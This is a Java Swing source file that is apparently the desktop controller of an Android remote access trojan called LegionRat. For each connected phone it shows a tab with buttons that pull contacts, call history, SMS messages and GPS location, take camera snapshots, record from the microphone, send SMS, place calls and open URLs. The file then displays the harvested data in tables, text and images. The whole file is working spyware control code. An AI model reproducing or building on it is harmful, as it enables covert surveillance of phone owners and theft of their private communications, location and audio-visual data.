import org.json.JSONArray;
import org.json.JSONObject;

import javax.swing.*;
import javax.swing.border.EmptyBorder;
import javax.swing.border.TitledBorder;
import javax.swing.table.DefaultTableModel;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.ByteArrayInputStream;
import java.util.Base64;
import javax.imageio.ImageIO;

/**
 * One tab per connected Android device.
 *
 * Layout:
 *  ┌──────────────────────────────────────────────────────┐
 *  │  Device Info panel (top)                              │
 *  ├──────────┬───────────────────────────────────────────┤
 *  │ Buttons  │  Result / data area                       │
 *  │ (left)   │  (center — table, text, or image)        │
 *  └──────────┴───────────────────────────────────────────┘
 *
 * "Old school dashboard" look: monospace, dark, neon buttons.
 */
public class DeviceTab extends JPanel {

    private final DeviceConnection dc;
    private final LegionRatDesktop server;

    /* UI components */
    private JTextArea infoArea;
    private JTable resultTable;
    private DefaultTableModel tableModel;
    private JTextArea resultText;
    private JLabel imageLabel;

    private static final Font MONO = new Font(Font.MONOSPACED, Font.PLAIN, 12);
    private static final Font MONO_BOLD = new Font(Font.MONOSPACED, Font.BOLD, 13);
    private static final Color BG_DARK = new Color(0x0F0F1A);
    private static final Color BG_MID = new Color(0x16213E);
    private static final Color ACCENT = new Color(0xE94560);
    private static final Color ACCENT2 = new Color(0x0F3460);
    private static final Color TEXT = new Color(0xCCCCCC);

    public DeviceTab(DeviceConnection dc, LegionRatDesktop server) {
        this.dc = dc;
        this.server = server;
        buildUI();
        populateDeviceInfo();
    }

    DeviceConnection getDeviceConnection() { return dc; }

    /* ================================================================ */
    /*  BUILD UI                                                         */
    /* ================================================================ */

    private void buildUI() {
        setLayout(new BorderLayout(6, 6));
        setBackground(new Color(0x1A1A2E));
        setBorder(new EmptyBorder(8, 8, 8, 8));

        // ── Top: Device Info ──
        infoArea = new JTextArea(3, 60);
        infoArea.setFont(MONO_BOLD);
        infoArea.setForeground(new Color(0x00FF41));
        infoArea.setBackground(BG_DARK);
        infoArea.setEditable(false);
        infoArea.setBorder(new EmptyBorder(6, 8, 6, 8));
        add(infoArea, BorderLayout.NORTH);

        // ── Left: Action Buttons ──
        JPanel buttonPanel = new JPanel();
        buttonPanel.setLayout(new BoxLayout(buttonPanel, BoxLayout.Y_AXIS));
        buttonPanel.setBackground(new Color(0x1A1A2E));
        buttonPanel.setBorder(BorderFactory.createTitledBorder(
                BorderFactory.createLineBorder(ACCENT2),
                "  COMMANDS  ", TitledBorder.LEFT, TitledBorder.TOP, MONO_BOLD, ACCENT));

        String[][] buttons = {
            {"Device Info",    "get_device_info"},
            {"Contacts",       "get_contacts"},
            {"Call History",   "get_call_history"},
            {"Messages",       "get_messages"},
            {"Location",       "get_location"},
            {"Camera Snap",    "camera_snapshot"},
            {"Mic Test",       "mic_test"},
            {"Vibrate",        "vibrate"},
        };

        for (String[] b : buttons) {
            JButton btn = makeButton(b[0]);
            btn.addActionListener(e -> dc.sendAction(b[1]));
            btn.setMaximumSize(new Dimension(160, 32));
            btn.setAlignmentX(Component.CENTER_ALIGNMENT);
            buttonPanel.add(btn);
            buttonPanel.add(Box.createVerticalStrut(4));
        }

        // Separator
        buttonPanel.add(Box.createVerticalStrut(8));
        JLabel customLbl = new JLabel("── Custom ──");
        customLbl.setFont(MONO);
        customLbl.setForeground(new Color(0x8B8B8B));
        customLbl.setAlignmentX(Component.CENTER_ALIGNMENT);
        buttonPanel.add(customLbl);
        buttonPanel.add(Box.createVerticalStrut(4));

        // Toast
        JPanel toastPanel = new JPanel(new BorderLayout(4, 0));
        toastPanel.setBackground(new Color(0x1A1A2E));
        toastPanel.setMaximumSize(new Dimension(180, 32));
        JTextField toastField = new JTextField("Hello!");
        toastField.setFont(MONO);
        toastField.setBackground(BG_MID);
        toastField.setForeground(Color.WHITE);
        JButton toastBtn = makeButton("Toast");
        toastBtn.addActionListener(e ->
                dc.sendAction("toast", "message", toastField.getText().trim()));
        toastPanel.add(toastField, BorderLayout.CENTER);
        toastPanel.add(toastBtn, BorderLayout.EAST);
        buttonPanel.add(toastPanel);
        buttonPanel.add(Box.createVerticalStrut(4));

        // Open URL
        JPanel urlPanel = new JPanel(new BorderLayout(4, 0));
        urlPanel.setBackground(new Color(0x1A1A2E));
        urlPanel.setMaximumSize(new Dimension(180, 32));
        JTextField urlField = new JTextField("https://example.com");
        urlField.setFont(MONO);
        urlField.setBackground(BG_MID);
        urlField.setForeground(Color.WHITE);
        JButton urlBtn = makeButton("URL");
        urlBtn.addActionListener(e ->
                dc.sendAction("open_url", "url", urlField.getText().trim()));
        urlPanel.add(urlField, BorderLayout.CENTER);
        urlPanel.add(urlBtn, BorderLayout.EAST);
        buttonPanel.add(urlPanel);
        buttonPanel.add(Box.createVerticalStrut(4));

        // Send SMS
        JPanel smsPanel = new JPanel(new BorderLayout(4, 0));
        smsPanel.setBackground(new Color(0x1A1A2E));
        smsPanel.setMaximumSize(new Dimension(180, 56));
        JTextField smsNum = new JTextField("+1234567890");
        smsNum.setFont(MONO);
        smsNum.setBackground(BG_MID);
        smsNum.setForeground(Color.WHITE);
        JTextField smsMsg = new JTextField("Test from LegionRat");
        smsMsg.setFont(MONO);
        smsMsg.setBackground(BG_MID);
        smsMsg.setForeground(Color.WHITE);
        JButton smsBtn = makeButton("SMS");
        smsBtn.addActionListener(e ->
                dc.sendAction("send_sms", "number", smsNum.getText().trim(),
                        "message", smsMsg.getText().trim()));
        JPanel smsInner = new JPanel(new GridLayout(2, 1, 2, 2));
        smsInner.setBackground(new Color(0x1A1A2E));
        smsInner.add(smsNum);
        smsInner.add(smsMsg);
        smsPanel.add(smsInner, BorderLayout.CENTER);
        smsPanel.add(smsBtn, BorderLayout.EAST);
        buttonPanel.add(smsPanel);
        buttonPanel.add(Box.createVerticalStrut(4));

        // Place Call
        JPanel callPanel = new JPanel(new BorderLayout(4, 0));
        callPanel.setBackground(new Color(0x1A1A2E));
        callPanel.setMaximumSize(new Dimension(180, 32));
        JTextField callNum = new JTextField("+1234567890");
        callNum.setFont(MONO);
        callNum.setBackground(BG_MID);
        callNum.setForeground(Color.WHITE);
        JButton callBtn = makeButton("Call");
        callBtn.addActionListener(e ->
                dc.sendAction("place_call", "number", callNum.getText().trim()));
        callPanel.add(callNum, BorderLayout.CENTER);
        callPanel.add(callBtn, BorderLayout.EAST);
        buttonPanel.add(callPanel);

        add(buttonPanel, BorderLayout.WEST);

        // ── Center: Results Area ──
        JTabbedPane resultTabs = new JTabbedPane();
        resultTabs.setBackground(BG_MID);
        resultTabs.setForeground(ACCENT);
        resultTabs.setFont(MONO_BOLD);

        // Table tab
        tableModel = new DefaultTableModel();
        resultTable = new JTable(tableModel);
        resultTable.setFont(MONO);
        resultTable.setRowHeight(22);
        resultTable.setGridColor(new Color(0x0F3460));
        JScrollPane tableScroll = new JScrollPane(resultTable);
        tableScroll.getViewport().setBackground(BG_DARK);
        resultTabs.addTab("Table", tableScroll);

        // Text tab
        resultText = new JTextArea();
        resultText.setFont(MONO);
        resultText.setForeground(new Color(0x00FF41));
        resultText.setBackground(BG_DARK);
        resultText.setEditable(false);
        resultText.setLineWrap(true);
        resultText.setWrapStyleWord(true);
        JScrollPane textScroll = new JScrollPane(resultText);
        resultTabs.addTab("Text", textScroll);

        // Image tab
        imageLabel = new JLabel("No image", SwingConstants.CENTER);
        imageLabel.setFont(MONO_BOLD);
        imageLabel.setForeground(new Color(0x8B8B8B));
        imageLabel.setBackground(BG_DARK);
        imageLabel.setOpaque(true);
        JScrollPane imgScroll = new JScrollPane(imageLabel);
        resultTabs.addTab("Image", imgScroll);

        add(resultTabs, BorderLayout.CENTER);
    }

    /* ================================================================ */
    /*  BUTTON FACTORY                                                   */
    /* ================================================================ */

    private JButton makeButton(String label) {
        JButton btn = new JButton(label);
        btn.setFont(MONO_BOLD);
        btn.setBackground(ACCENT2);
        btn.setForeground(Color.WHITE);
        btn.setFocusPainted(false);
        btn.setBorderPainted(false);
        btn.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        btn.addMouseListener(new java.awt.event.MouseAdapter() {
            public void mouseEntered(java.awt.event.MouseEvent e) {
                btn.setBackground(ACCENT);
            }
            public void mouseExited(java.awt.event.MouseEvent e) {
                btn.setBackground(ACCENT2);
            }
        });
        return btn;
    }

    /* ================================================================ */
    /*  POPULATE DEVICE INFO                                             */
    /* ================================================================ */

    private void populateDeviceInfo() {
        JSONObject info = dc.getDeviceInfo();
        if (info == null) {
            infoArea.setText("Waiting for device info…");
            return;
        }
        StringBuilder sb = new StringBuilder();
        sb.append("Device: ").append(info.optString("manufacturer", "?"))
          .append(" ").append(info.optString("model", "?"))
          .append("  |  Android ").append(info.optString("androidVersion", "?"))
          .append(" (API ").append(info.optInt("sdkInt", 0)).append(")")
          .append("  |  Brand: ").append(info.optString("brand", "?"))
          .append("  |  Fingerprint: ").append(info.optString("fingerprint", "?").substring(0, Math.min(40, info.optString("fingerprint", "").length())));
        infoArea.setText(sb.toString());
    }

    /* ================================================================ */
    /*  HANDLE RESPONSE FROM PHONE                                       */
    /* ================================================================ */

    void onResponse(JSONObject msg) {
        String action = msg.optString("action", "");
        String status = msg.optString("status", "");
        JSONObject data = msg.optJSONObject("data");

        if (!"ok".equals(status)) {
            String err = msg.optString("message", data != null ? data.optString("error", "Unknown error") : "Unknown error");
            resultText.setText("ERROR [" + action + "]: " + err);
            server.log("Error from " + dc.getDeviceLabel() + ": " + err);
            return;
        }

        if (data == null) {
            resultText.setText("OK [" + action + "] — no data");
            return;
        }

        switch (action) {
            case "get_device_info":
                showDeviceInfo(data);
                break;
            case "get_contacts":
                showContacts(data);
                break;
            case "get_call_history":
                showCallHistory(data);
                break;
            case "get_messages":
                showMessages(data);
                break;
            case "get_location":
                showLocation(data);
                break;
            case "camera_snapshot":
                showImage(data);
                break;
            case "mic_test":
                showMicResult(data);
                break;
            default:
                // Generic text display for vibrate, toast, url, sms, call
                resultText.setText("OK [" + action + "]\n" + data.toString(2));
                break;
        }

        server.log("Response OK: " + action + " from " + dc.getDeviceLabel());
    }

    /* ================================================================ */
    /*  DISPLAY HELPERS                                                   */
    /* ================================================================ */

    private void showDeviceInfo(JSONObject d) {
        resultText.setText(
            "=== Device Information ===\n\n" +
            "Manufacturer : " + d.optString("manufacturer") + "\n" +
            "Model        : " + d.optString("model") + "\n" +
            "Android Ver  : " + d.optString("androidVersion") + "\n" +
            "SDK Int      : " + d.optInt("sdkInt") + "\n" +
            "Device       : " + d.optString("device") + "\n" +
            "Brand        : " + d.optString("brand") + "\n" +
            "Fingerprint  : " + d.optString("fingerprint") + "\n"
        );
    }

    private void showContacts(JSONObject d) {
        JSONArray contacts = d.optJSONArray("contacts");
        if (contacts == null || contacts.length() == 0) {
            resultText.setText("No contacts found.");
            return;
        }

        tableModel.setRowCount(0);
        tableModel.setColumnCount(0);
        tableModel.addColumn("Name");
        tableModel.addColumn("Numbers");

        for (int i = 0; i < contacts.length(); i++) {
            JSONObject c = contacts.optJSONObject(i);
            if (c == null) continue;
            String name = c.optString("name", "");
            JSONArray nums = c.optJSONArray("numbers");
            StringBuilder numStr = new StringBuilder();
            if (nums != null) {
                for (int j = 0; j < nums.length(); j++) {
                    if (j > 0) numStr.append(", ");
                    numStr.append(nums.optString(j));
                }
            }
            tableModel.addRow(new Object[]{name, numStr.toString()});
        }

        resultText.setText("Loaded " + d.optInt("count", 0) + " contacts. See Table tab.");
    }

    private void showCallHistory(JSONObject d) {
        JSONArray calls = d.optJSONArray("calls");
        if (calls == null || calls.length() == 0) {
            resultText.setText("No call history found.");
            return;
        }

        tableModel.setRowCount(0);
        tableModel.setColumnCount(0);
        tableModel.addColumn("Number");
        tableModel.addColumn("Name");
        tableModel.addColumn("Type");
        tableModel.addColumn("Duration");
        tableModel.addColumn("Date");

        for (int i = 0; i < calls.length(); i++) {
            JSONObject c = calls.optJSONObject(i);
            if (c == null) continue;
            tableModel.addRow(new Object[]{
                c.optString("number", ""),
                c.optString("name", ""),
                c.optString("type", ""),
                c.optString("duration", ""),
                c.optString("date", "")
            });
        }

        resultText.setText("Loaded " + d.optInt("count", 0) + " calls. See Table tab.");
    }

    private void showMessages(JSONObject d) {
        JSONArray msgs = d.optJSONArray("messages");
        if (msgs == null || msgs.length() == 0) {
            resultText.setText("No messages found.");
            return;
        }

        tableModel.setRowCount(0);
        tableModel.setColumnCount(0);
        tableModel.addColumn("From");
        tableModel.addColumn("Date");
        tableModel.addColumn("Body");

        for (int i = 0; i < msgs.length(); i++) {
            JSONObject m = msgs.optJSONObject(i);
            if (m == null) continue;
            tableModel.addRow(new Object[]{
                m.optString("address", ""),
                m.optString("date", ""),
                m.optString("body", "")
            });
        }

        resultText.setText("Loaded " + d.optInt("count", 0) + " messages. See Table tab.");
    }

    private void showLocation(JSONObject d) {
        resultText.setText(
            "=== Location ===\n\n" +
            "Latitude  : " + d.opt("latitude") + "\n" +
            "Longitude : " + d.opt("longitude") + "\n" +
            "Accuracy  : " + d.opt("accuracy") + "\n" +
            "Provider  : " + d.optString("provider", "") + "\n" +
            "Time      : " + d.optString("time", "") + "\n" +
            (d.has("note") ? "Note      : " + d.optString("note") + "\n" : "")
        );
    }

    private void showImage(JSONObject d) {
        if (d.has("error")) {
            resultText.setText("Camera error: " + d.optString("error"));
            return;
        }
        String b64 = d.optString("imageBase64", "");
        if (b64.isEmpty()) {
            resultText.setText("No image data received.");
            return;
        }
        try {
            byte[] imgBytes = Base64.getDecoder().decode(b64);
            BufferedImage img = ImageIO.read(new ByteArrayInputStream(imgBytes));
            if (img != null) {
                // Scale to fit if too large
                int maxW = 640, maxH = 480;
                int w = img.getWidth(), h = img.getHeight();
                double scale = Math.min((double)maxW / w, (double)maxH / h);
                if (scale < 1.0) {
                    w = (int)(w * scale);
                    h = (int)(h * scale);
                    BufferedImage scaled = new BufferedImage(w, h, BufferedImage.TYPE_INT_RGB);
                    scaled.getGraphics().drawImage(img.getScaledInstance(w, h, java.awt.Image.SCALE_SMOOTH), 0, 0, null);
                    img = scaled;
                }
                ImageIcon icon = new ImageIcon(img);
                imageLabel.setIcon(icon);
                imageLabel.setText("");
                resultText.setText("Image received (" + d.optInt("size", 0) + " bytes). See Image tab.");
            } else {
                resultText.setText("Could not decode image.");
            }
        } catch (Exception e) {
            resultText.setText("Image decode error: " + e.getMessage());
        }
    }

    private void showMicResult(JSONObject d) {
        if (d.has("error")) {
            resultText.setText("Mic error: " + d.optString("error"));
            return;
        }
        int size = d.optInt("size", 0);
        int dur = d.optInt("duration", 0);
        resultText.setText(
            "=== Microphone Test ===\n\n" +
            "Duration : " + dur + " seconds\n" +
            "Format   : " + d.optString("format", "?") + "\n" +
            "Size     : " + size + " bytes\n\n" +
            "(Audio data received as base64 — " + size + " bytes)\n" +
            "Save the audioBase64 field to a .3gp file to play it."
        );
    }
}
